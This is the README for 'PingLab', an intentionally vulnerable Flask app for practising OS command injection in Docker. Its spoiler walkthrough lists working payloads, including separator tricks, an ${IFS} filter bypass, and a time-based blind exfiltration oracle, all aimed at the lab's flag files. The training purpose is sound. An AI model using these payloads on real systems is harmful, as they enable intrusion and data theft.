# 🧪 Command Injection Lab — "PingLab"

A hands-on, deliberately **vulnerable** web app for learning **OS command injection**.
It looks like a simple network *ping* tool, but every level is exploitable — each
one adds stronger input filtering so you can practise progressively harder bypasses
(perfect for demonstrating with **Burp Suite**).

> ⚠️ **This application is intentionally insecure.**
> Run it **only** on your own machine / an isolated lab network, inside the provided
> Docker container. **Never** expose it to the internet or run it on a production box.

---

## 🎯 The levels

| Level | Protection | Skill you practise |
|:---:|---|---|
| **1** | Client-side (JavaScript) IP validation only | Bypassing front-end validation (Burp / curl) |
| **2** | Server-side blacklist of `;` and `&` | Alternative command separators (`\|`, `$()`, `` ` ``) |
| **3** | Client-side **+** blacklist of `;` `&` space `/` | `${IFS}` for spaces, path-less file reads, brace expansion |
| **4** | Blacklist `;` `&` `\|` newline **+ blind** (no output shown) | Blind / **time-based** injection & exfiltration |

Each level hides a `flag_levelN.txt`. Capture all four 🚩

Every level page has a built-in **Hint** and a **Solution** spoiler, so viewers who
get stuck can keep moving.

---

## 🚀 How to install & run (recommended: Docker)

Docker is the easiest and safest way — one command, works the same on
Windows / macOS / Linux, and the vulnerable app stays sandboxed in a container
bound to `localhost` only.

```bash
# 1. Clone the repo
git clone https://github.com/0xaalyousef/command-injection-lab.git
cd command-injection-lab

# 2. Build & run
docker compose up --build
```

Then open **http://localhost:5000** in your browser. Done. 🎉

To stop it: press `Ctrl+C`, then `docker compose down`.

<details>
<summary>Don't have Docker Compose? Use plain Docker:</summary>

```bash
docker build -t pinglab .
docker run --rm -p 127.0.0.1:5000:5000 pinglab
```
</details>

---

## 🐍 Alternative: run it directly with Python (no Docker)

Works best on **Linux / macOS / WSL** (the payloads assume a Unix shell + `ping`).

```bash
git clone https://github.com/0xaalyousef/command-injection-lab.git
cd command-injection-lab

python3 -m venv venv
source venv/bin/activate        # Windows: venv\Scripts\activate
pip install -r requirements.txt

python app.py
```

Open **http://localhost:5000**.

> On Windows the injection payloads differ (it's `cmd.exe`, not `bash`), so for
> teaching Unix-style command injection, **Docker or WSL is strongly recommended**.

---

## 📺 What to tell your YouTube viewers

> **Recommended:** host it on **GitHub** and have viewers run it with **Docker**.

Suggested on-screen / description text:

> **Set up the lab (needs [Docker](https://docs.docker.com/get-docker/)):**
> ```bash
> git clone https://github.com/0xaalyousef/command-injection-lab.git
> cd command-injection-lab
> docker compose up --build
> ```
> Then open http://localhost:5000 and start with Level 1.

**Why this over "clone into `/var/www`":**
- ✅ **One command**, identical on every OS — far fewer "it doesn't work" comments.
- ✅ **Sandboxed** — it's intentionally vulnerable, so you *want* it isolated in a
  container, not running loose under your real web server.
- ✅ **Reproducible** — everyone gets the same Linux shell, so your payloads behave
  identically to what they see in your video.
- ✅ **Clean uninstall** — `docker compose down` / delete the folder; nothing left behind.

Dropping it in `/var/www/html` with Apache/PHP is the "classic" way, but it's more
setup, OS-specific, and leaves a vulnerable app attached to a real web server —
not worth it here.

---

## 🧰 Quick walkthrough (spoilers — for your own prep)

<details>
<summary>Click to reveal example payloads</summary>

**Level 1** — front-end only. In Burp, submit a valid IP (`127.0.0.1`), then in the
intercepted request change it to:
```
127.0.0.1; cat flag_level1.txt
```

**Level 2** — `;` and `&` blocked. Use another separator:
```
127.0.0.1 | cat flag_level2.txt
127.0.0.1 $(cat flag_level2.txt)
```

**Level 3** — `;` `&` space `/` blocked (and client-side). Bypass the JS with Burp,
then use `${IFS}` instead of spaces and read the file by name (no path needed):
```
127.0.0.1|cat${IFS}flag_level3.txt
127.0.0.1|{cat,flag_level3.txt}
```

**Level 4** — blind, and `;` `&` `|` newline blocked. Command substitution survives.
Confirm injection with a time delay:
```
127.0.0.1 $(sleep 5)
```
The response takes ~5s longer → injection confirmed. From there, exfiltrate
`flag_level4.txt` one character at a time with a time-based boolean oracle, e.g.:
```
127.0.0.1 $(if [ "$(cut -c1 flag_level4.txt)" = "F" ]; then sleep 5; fi)
```
Loop over positions/characters and watch the timing to recover the flag.
</details>

---

## 📁 Project layout

```
command-injection-lab/
├── app.py               # Flask app — the 4 vulnerable levels
├── requirements.txt
├── Dockerfile
├── docker-compose.yml
├── templates/           # base / index / level pages
├── static/style.css
└── flag_level{1..4}.txt # the capture-the-flag targets
```

---

## ⚖️ Disclaimer

This project is for **education and authorised security training only**. By using it
you agree to run it in an environment you own or are permitted to test. The authors
accept no liability for misuse. Learn to attack so you can learn to defend. 🛡️
